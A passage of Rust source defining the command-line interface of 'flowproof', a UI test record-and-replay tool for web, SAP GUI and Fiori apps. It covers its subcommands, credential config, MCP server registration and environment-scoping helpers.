//! `flowproof` CLI logic, exposed as a library so both the Rust binary and
//! the Python entry point (via PyO3) share one implementation.

mod agent_flow;
mod agent_surface;
mod capture;
pub mod config;
mod doctor;
mod mcp_codex;
mod mcp_install;
mod mcp_server;
mod mcp_tools;
mod suite;
mod suite_checkpoint;
mod suite_inputs;
mod suite_journal;
mod update_check;

// The falsifiability harness feeds committed fixture records through the
// SAME reader and verdict record and replay execute, so they are public.
pub use agent_flow::{side_effect_verdict, side_effects_of};

use std::path::{Path, PathBuf};
use std::time::Instant;

use clap::{Parser, Subcommand, ValueEnum};
use flowproof_agent::{code_author, FlowSpec};
use flowproof_driver::{AppDriver, UiaAppDriver};
use flowproof_replay::StepStatus;

/// Process exit codes: 0 = pass, 1 = test failure, 2 = error.
pub const EXIT_PASS: u8 = 0;
pub const EXIT_FAIL: u8 = 1;
pub const EXIT_ERROR: u8 = 2;

/// Scope the adapter's interactive browser lifetime to one CLI invocation.
/// The adapter reads this at launch and again when its driver is dropped.
fn with_keep_browser_open<T>(enabled: bool, action: impl FnOnce() -> T) -> T {
    if !enabled {
        return action();
    }
    const KEY: &str = "FLOWPROOF_KEEP_BROWSER_OPEN";
    let previous = std::env::var_os(KEY);
    std::env::set_var(KEY, "1");
    let result = action();
    match previous {
        Some(value) => std::env::set_var(KEY, value),
        None => std::env::remove_var(KEY),
    }
    result
}

/// Scope `run --leave-open` / `--attach` to one CLI invocation: the web
/// adapter reads the variable when it builds its driver.
fn with_kept_browser<T>(
    leave_open: Option<&Path>,
    attach: Option<&Path>,
    action: impl FnOnce() -> T,
) -> T {
    use flowproof_adapters::kept_browser::{ATTACH_ENV, LEAVE_OPEN_ENV};
    let (key, path) = match (attach, leave_open) {
        (Some(path), _) => (ATTACH_ENV, path),
        (None, Some(path)) => (LEAVE_OPEN_ENV, path),
        (None, None) => return action(),
    };
    let previous = std::env::var_os(key);
    std::env::set_var(key, path);
    let result = action();
    match previous {
        Some(value) => std::env::set_var(key, value),
        None => std::env::remove_var(key),
    }
    result
}

/// Whether this invocation runs in a kept browser (`--leave-open`/`--attach`).
fn kept_browser_requested() -> bool {
    use flowproof_adapters::kept_browser::{ATTACH_ENV, LEAVE_OPEN_ENV};
    std::env::var_os(LEAVE_OPEN_ENV).is_some() || std::env::var_os(ATTACH_ENV).is_some()
}

/// Resolve whether this invocation should show the browser: an explicit
/// `--headed`/`--headless` flag wins outright, then an ambient
/// `FLOWPROOF_HEADED` someone already set in their shell, then the command's
/// own default (`record` watches by default; `run` stays headless — see
/// `with_headed_mode`).
fn resolve_headed(headed: bool, headless: bool, default_headed: bool) -> bool {
    if headed {
        true
    } else if headless {
        false
    } else {
        std::env::var_os("FLOWPROOF_HEADED").is_some() || default_headed
    }
}

/// Scope `FLOWPROOF_HEADED` — the same variable `flowproof-adapters` already
/// reads — to one CLI invocation, so the resolved headed/headless decision
/// reaches the adapter without it needing to know which command is running.
/// Unlike `with_keep_browser_open`, this must be able to force the variable
/// *off* as well as on: an explicit `--headless` has to win even when
/// `FLOWPROOF_HEADED` is already set in the caller's environment.
fn with_headed_mode<T>(headed: bool, action: impl FnOnce() -> T) -> T {
    const KEY: &str = "FLOWPROOF_HEADED";
    let previous = std::env::var_os(KEY);
    if headed {
        std::env::set_var(KEY, "1");
    } else {
        std::env::remove_var(KEY);
    }
    let result = action();
    match previous {
        Some(value) => std::env::set_var(KEY, value),
        None => std::env::remove_var(KEY),
    }
    result
}

#[derive(Parser)]
#[command(name = "flowproof", version, about)]
pub struct Cli {
    #[command(subcommand)]
    command: Command,
}

/// Authoring backend selection for record/heal.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, ValueEnum)]
enum ExportFormat {
    /// The Automators Tosca migrator's test-case JSON (`file_format: JSON`).
    #[default]
    ToscaJson,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, ValueEnum)]
enum AuthorArg {
    /// Model-ground plain steps; visibly fall back to rules if no model exists.
    #[default]
    Auto,
    /// Deterministic rules only.
    Rules,
    /// Model for every plain UI step; explicit/structured forms stay deterministic.
    Llm,
}

impl From<AuthorArg> for flowproof_agent::Author {
    fn from(value: AuthorArg) -> Self {
        match value {
            AuthorArg::Auto => flowproof_agent::Author::Auto,
            AuthorArg::Rules => flowproof_agent::Author::Rules,
            AuthorArg::Llm => flowproof_agent::Author::Llm,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, ValueEnum)]
enum RecordingDetailArg {
    /// Capture one screenshot per step.
    #[default]
    Full,
    /// Capture the initial state, every fifth step, and the final state.
    Low,
    /// Do not capture screenshots or create a video.
    Off,
}

impl From<RecordingDetailArg> for flowproof_driver::RecordingDetail {
    fn from(value: RecordingDetailArg) -> Self {
        match value {
            RecordingDetailArg::Full => flowproof_driver::RecordingDetail::Full,
            RecordingDetailArg::Low => flowproof_driver::RecordingDetail::Low,
            RecordingDetailArg::Off => flowproof_driver::RecordingDetail::Off,
        }
    }
}

fn recording_options(
    detail: RecordingDetailArg,
    video: bool,
    highlight_cursor: bool,
) -> flowproof_driver::RecordingOptions {
    flowproof_driver::RecordingOptions {
        detail: detail.into(),
        video,
        highlight_cursor,
    }
}

/// `flowproof session <action>` — see [`Command::Session`].
#[derive(Subcommand)]
enum SessionAction {
    /// Close the browser a `run --leave-open <FILE>` left open, and remove
    /// its profile and the session file. Nothing to close is not an error.
    Close {
        /// The session file `--leave-open` wrote.
        file: PathBuf,
    },
}

/// `flowproof config <action>` — see [`Command::Config`].
#[derive(Subcommand)]
enum ConfigAction {
    /// SAP GUI: user, password, client, language, and the SAP Logon
    /// connection name. Prompts interactively unless any flag is given.
    Sap {
        #[arg(long)]
        user: Option<String>,
        #[arg(long)]
        password: Option<String>,
        #[arg(long)]
        client: Option<String>,
        #[arg(long)]
        language: Option<String>,
        #[arg(long)]
        connection: Option<String>,
        #[arg(long = "clear-user")]
        clear_user: bool,
        #[arg(long = "clear-password")]
        clear_password: bool,
        #[arg(long = "clear-client")]
        clear_client: bool,
        #[arg(long = "clear-language")]
        clear_language: bool,
        #[arg(long = "clear-connection")]
        clear_connection: bool,
        /// Remove the entire `sap:` block in one call. Rejected if combined
        /// with any other flag on this command.
        #[arg(long = "clear-all")]
        clear_all: bool,
    },
    /// Fiori: user, password, client, language, and the launchpad base
    /// URL — an identity independent of `sap`, not shared with it
    /// (plans/001-credential-config.md, "Two profiles, not one identity").
    Fiori {
        #[arg(long)]
        user: Option<String>,
        #[arg(long)]
        password: Option<String>,
        #[arg(long)]
        client: Option<String>,
        #[arg(long)]
        language: Option<String>,
        #[arg(long = "base-url")]
        base_url: Option<String>,
        #[arg(long = "clear-user")]
        clear_user: bool,
        #[arg(long = "clear-password")]
        clear_password: bool,
        #[arg(long = "clear-client")]
        clear_client: bool,
        #[arg(long = "clear-language")]
        clear_language: bool,
        #[arg(long = "clear-base-url")]
        clear_base_url: bool,
        /// Remove the entire `fiori:` block in one call. Rejected if
        /// combined with any other flag on this command.
        #[arg(long = "clear-all")]
        clear_all: bool,
    },
    /// AI authoring: provider and API key for model-assisted recording/doc
    /// authoring. Prompts interactively unless any flag is given; model is an
    /// advanced flag-only override.
    Ai {
        #[arg(long, value_enum)]
        provider: Option<config::AiProvider>,
        #[arg(long = "api-key")]
        api_key: Option<String>,
        #[arg(long)]
        model: Option<String>,
        /// Anthropic only: the workspace an organization-level key bills to
        /// (sent as `anthropic-workspace-id`). A workspace-scoped key needs none.
        #[arg(long = "workspace-id")]
        workspace_id: Option<String>,
        #[arg(long = "clear-api-key")]
        clear_api_key: bool,
        #[arg(long = "clear-model")]
        clear_model: bool,
        #[arg(long = "clear-workspace-id")]
        clear_workspace_id: bool,
    },
    /// Print the config file's path and contents, password masked.
    Show,
    /// Print the resolved config file path alone (for scripting or opening
    /// in an editor).
    Path,
    /// Install the `flowproof-config` Agent Skill into the current
    /// directory, so a coding agent (Claude Code, or anything reading the
    /// shared `.agents/skills/` convention — Codex CLI, GitHub Copilot,
    /// Cursor, Gemini CLI) can walk the user through `sap`/`fiori`
    /// (plans/003-agent-config-skill.md). Defaults to writing both
    /// `.claude/skills/` and `.agents/skills/`.
    Skill {
        /// Write only `.claude/skills/flowproof-config/SKILL.md`.
        #[arg(long)]
        claude: bool,
        /// Write only `.agents/skills/flowproof-config/SKILL.md`.
        #[arg(long)]
        agents: bool,
        /// Also write to `<dir>/flowproof-config/SKILL.md` — for a harness
        /// that reads neither `.claude/skills/` nor `.agents/skills/`.
        #[arg(long)]
        dir: Option<PathBuf>,
        /// Overwrite a target file that already exists with different
        /// content.
        #[arg(long)]
        force: bool,
    },
}

/// `flowproof mcp <action>`; with none, `flowproof mcp` serves.
#[derive(Subcommand)]
enum McpAction {
    /// Register `flowproof mcp` with the coding agents this project uses:
    /// `.mcp.json` (Claude Code, GitHub Copilot) always, plus
    /// `.cursor/mcp.json` and `.gemini/settings.json` where those folders
    /// exist. `--claude`, `--cursor` and `--gemini` narrow it to those.
    Install {
        /// Write only `.mcp.json` (Claude Code, GitHub Copilot).
        #[arg(long)]
        claude: bool,
        /// Write only `.cursor/mcp.json`.
        #[arg(long)]
        cursor: bool,
        /// Write only `.gemini/settings.json`.
        #[arg(long)]
        gemini: bool,
        /// Register the server with the Claude desktop app, in its
        /// per-user `claude_desktop_config.json`. On its own, writes
        /// nothing into the project.
        #[arg(long)]
        claude_desktop: bool,
        /// Register the server with Codex (CLI, IDE extension and desktop
        /// app), in its per-user `config.toml` under `$CODEX_HOME` or
        /// `~/.codex`. On its own, writes nothing into the project.
        #[arg(long)]
        codex: bool,
        /// Print the entry for a client this command does not know, and
        /// write nothing.
        #[arg(long)]
        print: bool,
        /// Replace a `flowproof` entry that is already there with
        /// different content, or with `--remove`, remove one that does not
        /// match.
        #[arg(long)]
        force: bool,
        /// Start this engine instead of `flowproof` from PATH: an absolute
        /// path, for an engine that is not on PATH (Flowproof Desktop passes
        /// the one it bundles).
        #[arg(long, value_name = "PATH")]
        command: Option<String>,
        /// Take the `flowproof` entry out instead of adding it. An entry
        /// other than the one install would write stays unless `--force`.
        /// Skill files are left in place.
        #[arg(long, conflicts_with = "print")]
        remove: bool,
    },
}

#[derive(Subcommand)]
enum Command {
    /// Manage flowproof's own global, per-machine config file: SAP GUI and
    /// Fiori credentials, seeded into the environment as a fallback so
    /// `${VAR}` resolution picks them up (plans/001-credential-config.md).
    /// Writes only — nothing here is checked against a live system, since
    /// SAP already gives a specific error the first time a bad value is
    /// actually used at record/run time.
    Config {
        #[command(subcommand)]
        action: ConfigAction,
    },
    /// Manage browsers `run --leave-open` kept open between runs.
    Session {
        #[command(subcommand)]
        action: SessionAction,
    },
    /// Record a flow from a YAML spec: perform it once against the live app
    /// and write a deterministic trace next to the spec.
    Record {
        /// Path to the YAML flow spec (e.g. calc.flow.yaml).
        spec: PathBuf,
        /// Output trace file (default: <spec>.trace.jsonl next to the spec).
        #[arg(short, long)]
        out: Option<PathBuf>,
        /// Business-data values file to load before resolving ${VAR}s.
        #[arg(long)]
        vars: Option<PathBuf>,
        /// Business-data override, repeatable as KEY=VALUE.
        #[arg(long = "var", value_name = "KEY=VALUE")]
        var: Vec<String>,
        /// Emit the result as JSON on stdout (for programmatic callers).
        #[arg(long)]
        json: bool,
        /// Authoring backend: rules, llm, or auto (model intent with a visible no-model fallback).
        #[arg(long, value_enum, default_value_t)]
        author: AuthorArg,
        /// Incremental re-record: reuse every old step whose target still
        /// resolves; re-author only what drifted (needs an existing trace).
        #[arg(long)]
        reuse: bool,
        /// Pick up where the last recording of this flow stopped: replay the
        /// steps a failed recording got through (its checkpoint), or else the
        /// existing trace's, and author only from where they stop matching.
        /// Each replayed step is checked against the live app first. Unlike
        /// `--reuse`, repair still runs, and with nothing to resume from it
        /// records from the start.
        #[arg(long, conflicts_with = "reuse")]
        resume: bool,
        /// With `--resume`, after a recording stopped at a step: what the
        /// model missed there, in your own words ("the success message is the
        /// green banner at the top"). It is given to the model, with what was
        /// already tried, when that step is worked on again. It steers how
        /// the step is found or checked; it never changes what a check
        /// expects. Sent to the model backend, so leave out secrets.
        #[arg(long, requires = "resume", value_parser = note_arg)]
        note: Option<String>,
        /// Replay the trace once, immediately, and refuse the recording if it
        /// cannot reproduce itself. PERFORMS THE FLOW A SECOND TIME against
        /// the live app, repeating whatever it does - orders, e-mails,
        /// payments - so it is opt-in rather than the default.
        #[arg(long)]
        verify: bool,
        /// Show Chromium and keep it open after the flow finishes. Close the
        /// flow window to let Flowproof exit.
        #[arg(long, conflicts_with = "json")]
        keep_open: bool,
        /// Show Chromium during recording. Already the default; this makes
        /// it explicit and overrides FLOWPROOF_HEADED if unset elsewhere.
        #[arg(long, conflicts_with = "headless")]
        headed: bool,
        /// Record headless (hide Chromium), overriding the default and any
        /// ambient FLOWPROOF_HEADED for this run.
        #[arg(long, conflicts_with_all = ["headed", "keep_open"])]
        headless: bool,
        /// Visual capture density: full, low, or off.
        #[arg(long, value_enum, default_value_t)]
        recording_detail: RecordingDetailArg,
        /// Assemble screenshot checkpoints into recording.gif (off by default).
        #[arg(long)]
        video: bool,
        /// Draw a visible cursor and prominent click halo into recordings.
        #[arg(long)]
        highlight_cursor: bool,
        /// Disable the autonomous repair loop: on a failure, stop and report
        /// it immediately instead of asking the configured model to patch
        /// the `.flow.yaml` and retry (bounded, default 3 attempts). Repair
        /// only engages when an authoring model is configured; it never
        /// edits anything other than the failing `steps:` entry.
        #[arg(long)]
        no_repair: bool,
        /// How many times the repair loop runs the flow again after a
        /// failure, 1–10 (default 3), asking the model for a fix before
        /// each. When its answer changes nothing the flow runs again
        /// unchanged; repair stops sooner only when a run passes or fails on
        /// something no run can change, such as a missing variable.
        #[arg(long, value_parser = clap::value_parser!(u8).range(1..=10), conflicts_with = "no_repair")]
        repair_attempts: Option<u8>,
        /// `app: agent` only: drive a live, interactive terminal
        /// conversation with the real agent instead of a one-shot recording.
        /// The spec's `steps:` must contain exactly one `conversation:
        /// interactive` placeholder; this replaces just that line with the
        /// deliveries you typed (plan 12 / issue #375). `command:` driver
        /// only for now.
        #[arg(long)]
        agent_conversation: bool,
        /// Allow the governing suite.yaml's `env_from` and
        /// `before_each`/`after_each` hooks to run (shell via `sh -c`). Off by
        /// default so recording a flow inside an untrusted folder cannot
        /// execute its suite. `FLOWPROOF_ALLOW_EXEC=1` is an equal opt-in.
        #[arg(long = "allow-exec")]
        allow_exec: bool,
        /// Let the authoring model make up a value for a field when the step
        /// gives none and no supplied value (`--vars`, `--var`) fits. Off by
        /// default: such a step stops the recording and says which data is
        /// missing, so a made-up value is never recorded without the person
        /// having agreed to it. With it, the result lists what was made up.
        #[arg(long = "invent-data")]
        invent_data: bool,
    },
    /// Deterministically replay a recorded flow (zero LLM calls). Point it
    /// at a DIRECTORY to run every *.flow.yaml under it as a suite with one
    /// merged junit.xml.
    Run {
        /// Path to the YAML flow spec the trace was recorded from, or a
        /// directory of specs.
        spec: PathBuf,
        /// Trace file (default: the trace `record` wrote for this spec).
        #[arg(short, long)]
        trace: Option<PathBuf>,
        /// Business-data values file to load before resolving ${VAR}s.
        #[arg(long)]
        vars: Option<PathBuf>,
        /// Business-data override, repeatable as KEY=VALUE.
        #[arg(long = "var", value_name = "KEY=VALUE")]
        var: Vec<String>,
        /// Emit the full report as JSON on stdout (for programmatic callers).
        #[arg(long)]
        json: bool,
        /// Re-run a FAILED flow up to this many extra times before calling
        /// it failed — absorbs infra flakiness (default 0, no retries).
        #[arg(long, default_value_t = 0)]
        retries: u8,
        /// Replay only from this step of the spec's `steps:`, counted from 1
        /// as the file reads (an `in:` block's steps one by one, a `when:` or
        /// `repeat:` block once). Earlier steps are reported skipped, `not
        /// selected`; the app is launched as usual, so the run starts from
        /// wherever the app opens. One flow only.
        #[arg(long, value_name = "N")]
        from: Option<u32>,
        /// Replay only up to and including this step (see `--from`).
        #[arg(long, value_name = "N")]
        until: Option<u32>,
        /// Web flows: leave the browser open when the run ends, recorded in
        /// this private session file, so a later `--attach` can carry on in
        /// it. Close it with `flowproof session close <FILE>`. One flow only.
        /// The browser is shown unless `--headless` is given, and stays
        /// that way for every run that attaches to it.
        #[arg(long, value_name = "FILE", conflicts_with_all = ["keep_open", "attach"])]
        leave_open: Option<PathBuf>,
        /// Web flows: run in the browser an earlier `--leave-open` left open,
        /// from the page it is on, instead of launching one and opening the
        /// flow's `url:`. The browser stays open afterwards, shown or
        /// hidden as `--leave-open` started it: `--headed` and `--headless`
        /// change nothing here.
        #[arg(long, value_name = "FILE", conflicts_with = "keep_open")]
        attach: Option<PathBuf>,
        #[command(flatten)]
        recovery: suite_checkpoint::RecoveryArgs,
        /// Suite runs only: record any spec whose trace is missing, then
        /// replay it (default: traceless specs are reported as skipped).
        #[arg(long)]
        record_missing: bool,
        /// Authoring backend used only when --record-missing records a suite flow.
        #[arg(long, value_enum, default_value_t)]
        author: AuthorArg,
        /// Suite runs only: a missing trace is a hard error (pre-0.2.2
        /// behavior) instead of a skipped flow. For CI that must not let
        /// coverage silently shrink. Single-spec runs always error.
        #[arg(long, conflicts_with = "record_missing")]
        strict: bool,
        /// Show Chromium and keep it open after one flow finishes. Close the
        /// flow window to let Flowproof exit. Not available for suites.
        #[arg(long, conflicts_with = "json")]
        keep_open: bool,
        /// Show Chromium during this run, overriding the (headless) default
        /// and any ambient FLOWPROOF_HEADED.
        #[arg(long, conflicts_with = "headless")]
        headed: bool,
        /// Force headless (hide Chromium). Already the default; this makes
        /// it explicit and overrides an ambient FLOWPROOF_HEADED.
        #[arg(long, conflicts_with_all = ["headed", "keep_open"])]
        headless: bool,
        /// Visual capture density: full, low, or off.
        #[arg(long, value_enum, default_value_t)]
        recording_detail: RecordingDetailArg,
        /// Assemble screenshot checkpoints into recording.gif (off by default).
        #[arg(long)]
        video: bool,
        /// Draw a visible cursor and prominent click halo into recordings.
        #[arg(long)]
        highlight_cursor: bool,
        /// Allow the governing suite.yaml's `env_from` and
        /// `before_each`/`after_each` hooks to run (shell via `sh -c`). Off by
        /// default so a flow replayed inside an untrusted folder cannot
        /// execute its suite — replay is otherwise billed as side-effect-free.
        /// `FLOWPROOF_ALLOW_EXEC=1` is an equal opt-in for CI.
        #[arg(long = "allow-exec")]
        allow_exec: bool,
    },
    /// Serve flowproof to a coding agent (Claude Code, Codex CLI, Cursor, VS
    /// Code) as an MCP tool server over stdio, so the agent can replay flows
    /// itself. The client spawns this command; it is not run by hand. Not to
    /// be confused with a flow's `mcp:` block, where flowproof stands in for
    /// the tool server of the agent under test.
    Mcp {
        #[command(subcommand)]
        action: Option<McpAction>,
    },
    /// Internal: the stdio MCP stand-in the agent spawns as its server
    /// command. Not run by hand - flowproof injects
    /// `FLOWPROOF_MCP_SERVER_<NAME>` into the agent's environment pointing
    /// here, and reads its context from `FLOWPROOF_MCP_DIR` /
    /// `FLOWPROOF_MCP_MODE`. Bridges JSON-RPC over stdin/stdout: record
    /// forwards to the real server and captures, replay serves the recorded
    /// lane with no external process.
    #[command(hide = true)]
    McpStdio {
        /// The server name, matching its `<name>.plan.json` in the run dir.
        #[arg(long)]
        server: String,
    },
    /// Capture what a tool sends on the wire: a byte-fidelity HTTP endpoint
    /// for debugging serialization. Point a tool-under-test's HTTP connection
    /// here instead of its real target; every request is printed and saved
    /// (method, path, all headers, raw body as text AND hexdump, plus any SAP
    /// `/BA1/`-style namespace field names), and answered 200 so the send
    /// side completes. Binds all interfaces, unauthenticated - run it
    /// deliberately, Ctrl-C to stop.
    Capture {
        /// TCP port to listen on (binds 0.0.0.0).
        #[arg(long)]
        port: u16,
        /// Directory for the per-request `req-NNN.txt` files (created if
        /// missing).
        #[arg(long, default_value = "./captured")]
        out: PathBuf,
        /// Emit a structured JSON-Lines report on stdout, one object per
        /// request, instead of the human view.
        #[arg(long)]
        json: bool,
    },
    /// Fold a suite's control-bearing flows into a control-coverage report:
    /// one entry per `control:` block with its pass/fail/capability-error
    /// verdict, and for `assert_no_secret_leak` flows the secrets_checked /
    /// corpus / excluded fields. READS the persisted run record `flowproof
    /// run` wrote (never re-replays); emitted as YAML (default) or JSON. With
    /// `--since <run-id>` it diffs the latest record against that one instead.
    Audit {
        /// Directory of specs to audit as a suite.
        dir: PathBuf,
        /// Emit JSON instead of YAML.
        #[arg(long)]
        json: bool,
        /// Audit a specific run record by id, instead of the latest.
        #[arg(long)]
        run: Option<String>,
        /// Diff the latest run record against this earlier run-id: emit added,
        /// removed, and verdict-changed controls.
        #[arg(long, conflicts_with = "run")]
        since: Option<String>,
    },
    /// Check that an agent's model traffic reaches flowproof, that SAP
    /// GUI / Fiori is reachable, or that AI authoring config can call a
    /// model, before you write a spec or spend a key or credential on it.
    /// Exactly one of `--agent`, `--sap`, `--fiori`, `--ai`.
    ///
    /// `--agent` starts the proxy, runs the command once, and reports what
    /// ARRIVED — it deliberately does not tell you the wiring is correct,
    /// because an agent with two clients can reach the proxy with one and
    /// the real provider with the other. `--sap`/`--fiori` read whatever
    /// `flowproof config` seeded into the environment and report what they
    /// can reach: `--sap` only ever observes (never submits a credential —
    /// SAP already rejects a bad one on its own); `--fiori` also attempts a
    /// real login when `FIORI_USER`/`FIORI_PASSWORD` are both configured, so
    /// it must never run in CI or on any repeated trigger — see
    /// plans/002-sap-fiori-doctor.md.
    Doctor {
        /// The command that starts the agent, exactly as `agent.command:`
        /// would spell it.
        #[arg(long, conflicts_with_all = ["sap", "fiori", "ai"])]
        agent: Option<String>,
        /// Check SAP GUI: is SAP Logon reachable, and what does the
        /// configured connection (`SAP_CONNECTION`) currently show?
        /// Observation only — never submits a credential.
        #[arg(long, conflicts_with_all = ["fiori", "ai"])]
        sap: bool,
        /// Check Fiori: is the launchpad URL reachable, and — only when
        /// FIORI_USER/FIORI_PASSWORD are configured — does a real login
        /// work? NOT CI-safe: a wrong password is a real failed logon on a
        /// live system, so this is a manual, occasional check only.
        #[arg(long, conflicts_with = "ai")]
        fiori: bool,
        /// Check AI authoring config: provider, key presence, endpoint, and a
        /// tiny model call. Prints no API key material.
        #[arg(long)]
        ai: bool,
        /// Seconds to let the agent run before giving up (`--agent`), or the
        /// Fiori login attempt before giving up (`--fiori`). Unused by
        /// `--sap`, which never waits on anything external.
        #[arg(long, default_value_t = 60)]
        timeout: u64,
        /// The task handed to the agent through FLOWPROOF_PROMPT
        /// (`--agent` only).
        #[arg(long, default_value = "Say hello.")]
        prompt: String,
        /// Emit the whole report as one JSON object instead of human text
        /// (the exit code still carries pass/fail/error).
        #[arg(long)]
        json: bool,
    },
    /// EXPERIMENTAL: draft a `.flow.yaml` from a requirement/test-case
    /// document (PDF export from a test-management tool). DRAFT only —
    /// still needs a live `record` pass to resolve any flagged steps.
    AuthorFromDoc {
        /// Path to the test-case document (PDF).
        doc: PathBuf,
        /// Target app id (e.g. sap, web, calc).
        #[arg(long, required_unless_present = "check")]
        app: Option<String>,
        /// Flow name, written into the draft's `name:` field. Not used with
        /// several test cases: each flow is named after its test case.
        #[arg(long)]
        name: Option<String>,
        /// The draft file, or with several test cases the folder each one's
        /// flow is written into.
        #[arg(short, long, required_unless_present = "check")]
        out: Option<PathBuf>,
        /// Which test case to draft when the document holds several (an
        /// ALM test-set report): its number as `--check` lists them, its
        /// name, or its ID. Repeat it, or give `all`, to draft several, each
        /// into its own flow.
        #[arg(long)]
        test_case: Vec<String>,
        /// Only read the document and report the test cases and steps it
        /// holds; nothing is sent to a model and nothing is written.
        #[arg(long)]
        check: bool,
        /// Print the result as one JSON object: the files written and every
        /// drafted step with its kind (action, assert, flagged, out_of_scope).
        #[arg(long)]
        json: bool,
    },
    /// EXPERIMENTAL: draft a `.flow.yaml` from a screen recording. The video
    /// is decoded by the ffmpeg that ships with flowproof (FLOWPROOF_FFMPEG
    /// names another), its changed frames go to the model in one call, and
    /// the draft never asserts: a recording shows what happened, not what
    /// should. Still needs a live `record`.
    AuthorFromVideo {
        /// The screen recording (mp4, mov, webm, …).
        #[arg(required_unless_present = "frames_dir")]
        video: Option<PathBuf>,
        /// Target app id (e.g. web, sap).
        #[arg(long, required_unless_present_any = ["check", "frames_out"])]
        app: Option<String>,
        /// Flow name, written into the draft's `name:` field.
        #[arg(long, required_unless_present_any = ["check", "frames_out"])]
        name: Option<String>,
        /// Where the flow starts, when the recording's address bar does not
        /// show it; written as the first step.
        #[arg(long)]
        url: Option<String>,
        /// The draft file.
        #[arg(short, long, required_unless_present_any = ["check", "frames_out"])]
        out: Option<PathBuf>,
        /// Only choose the frames a draft would be made from and write them
        /// into this (new or empty) folder as JPEGs, with `manifest.json`
        /// giving each one's time; nothing is sent to a model and no draft
        /// is written. For looking at what the model would see, and for the
        /// evals in `evals/video-to-flow`.
        #[arg(long, value_name = "DIR", conflicts_with = "check")]
        frames_out: Option<PathBuf>,
        /// Draft from frames `--frames-out` wrote earlier instead of from a
        /// video: no ffmpeg is needed, and the same frames can be drafted
        /// again after a prompt change (the evals in `evals/video-to-flow`).
        #[arg(
            long,
            value_name = "DIR",
            conflicts_with_all = ["video", "check", "frames_out"]
        )]
        frames_dir: Option<PathBuf>,
        /// Only read the video and report its length and picture size; which
        /// frames are sent is decided when drafting. Nothing is sent to a
        /// model and nothing is written.
        #[arg(long)]
        check: bool,
        /// Print the result as one JSON object: the draft file and every
        /// drafted step with its kind (action, flagged, out_of_scope).
        #[arg(long)]
        json: bool,
    },
    /// Convert a recorded trace to another tool's test format. Steps the
    /// target cannot express are listed on stderr, never dropped silently.
    Export {
        /// Trace file, or a flow spec whose trace `record` wrote.
        path: PathBuf,
        /// Target format.
        #[arg(long, value_enum, default_value_t)]
        format: ExportFormat,
        /// Write here instead of stdout.
        #[arg(short, long)]
        out: Option<PathBuf>,
    },
    /// EXPERIMENTAL: draft a `.flow.yaml` that reaches a stated outcome,
    /// from the app's own source code. DRAFT only: each step cites the
    /// line it came from, and a live `record` pass still proves it.
    AuthorFromCode {
        /// The app's source checkout (or the folder the app lives in).
        repo: PathBuf,
        /// What the flow should prove, e.g. "the order is confirmed with a number".
        #[arg(long)]
        goal: String,
        /// Target app id (e.g. web, fiori).
        #[arg(long, default_value = "web")]
        app: String,
        /// Flow name, written into the draft's `name:` field.
        #[arg(long)]
        name: String,
        /// Starting address, written into the draft's `url:` field.
        #[arg(long)]
        url: Option<String>,
        #[arg(short, long)]
        out: PathBuf,
        /// Print the result as one JSON object: the file written and every
        /// drafted step with its kind and the source line it rests on.
        #[arg(long)]
        json: bool,
    },
    /// Re-author the flow against the live app and propose a reviewable
    /// trace diff. Never modifies the trace unless --apply is passed.
    Heal {
        /// Path to the YAML flow spec.
        spec: PathBuf,
        /// Trace file (default: the trace `record` wrote for this spec).
        #[arg(short, long)]
        trace: Option<PathBuf>,
        /// Replace the trace with the proposal (explicit opt-in).
        #[arg(long)]
        apply: bool,
        /// Replace the trace with the proposal an earlier heal already wrote,
        /// without re-recording: applies exactly what was reviewed.
        #[arg(long, conflicts_with_all = ["apply", "from_run"])]
        apply_proposal: bool,
        /// Business-data values file to load before resolving ${VAR}s.
        #[arg(long, conflicts_with = "from_run")]
        vars: Option<PathBuf>,
        /// Business-data override, repeatable as KEY=VALUE.
        #[arg(long = "var", value_name = "KEY=VALUE", conflicts_with = "from_run")]
        var: Vec<String>,
        /// Show Chromium while re-recording.
        #[arg(long, conflicts_with_all = ["headless", "from_run"])]
        headed: bool,
        /// Re-record headless, overriding any ambient FLOWPROOF_HEADED.
        #[arg(long, conflicts_with = "from_run")]
        headless: bool,
        /// Emit the heal report as JSON on stdout (for programmatic callers).
        #[arg(long)]
        json: bool,
        /// Authoring backend: rules, llm, or auto (model intent with a visible no-model fallback).
        #[arg(long, value_enum, default_value_t)]
        author: AuthorArg,
        /// Repair only the steps this replay found through a fallback
        /// selector (its run directory or result.json), without re-recording.
        #[arg(long, value_name = "RUN")]
        from_run: Option<PathBuf>,
        /// With --from-run, repair only this step (repeatable), so a
        /// reviewer can accept some of the fallback repairs and not others.
        #[arg(long = "step", value_name = "ID", requires = "from_run")]
        steps: Vec<String>,
    },
}

/// Default trace path for a spec: `calc.flow.yaml` → `calc.trace.jsonl`.
pub fn default_trace_path(spec: &Path) -> PathBuf {
    let stem = spec
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_default();
    let base = stem.strip_suffix(".flow.yaml").unwrap_or_else(|| {
        stem.strip_suffix(".yaml")
            .or_else(|| stem.strip_suffix(".yml"))
            .unwrap_or(&stem)
    });
    spec.with_file_name(format!("{base}.trace.jsonl"))
}

pub fn default_values_path(spec: &Path) -> PathBuf {
    let stem = spec
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_default();
    let base = stem.strip_suffix(".flow.yaml").unwrap_or_else(|| {
        stem.strip_suffix(".yaml")
            .or_else(|| stem.strip_suffix(".yml"))
            .unwrap_or(&stem)
    });
    spec.with_file_name(format!("{base}.values.yaml"))
}

#[derive(Debug, Clone, Default)]
struct ValuesArgs {
    vars_file: Option<PathBuf>,
    vars: Vec<String>,
}

/// Pick the driver implementation for an app id — the browser driver for
/// `web`, SAP GUI Scripting for `sap`, the platform UIA driver otherwise.
pub fn driver_for(app: &str) -> Result<Box<dyn AppDriver>, String> {
    if app == "web" {
        let driver = flowproof_adapters::WebAppDriver::new().map_err(|e| e.to_string())?;
        return Ok(Box::new(driver));
    }
    if app == "sap" {
        #[cfg(windows)]
        {
            let driver = flowproof_adapters::SapAppDriver::new().map_err(|e| e.to_string())?;
            return Ok(Box::new(driver));
        }
        #[cfg(not(windows))]
        return Err("app 'sap' needs SAP GUI Scripting (COM), which exists only on Windows".into());
    }
    if app == "vision" {
        #[cfg(windows)]
        {
            let driver = flowproof_adapters::VisionAppDriver::new().map_err(|e| e.to_string())?;
            return Ok(Box::new(driver));
        }
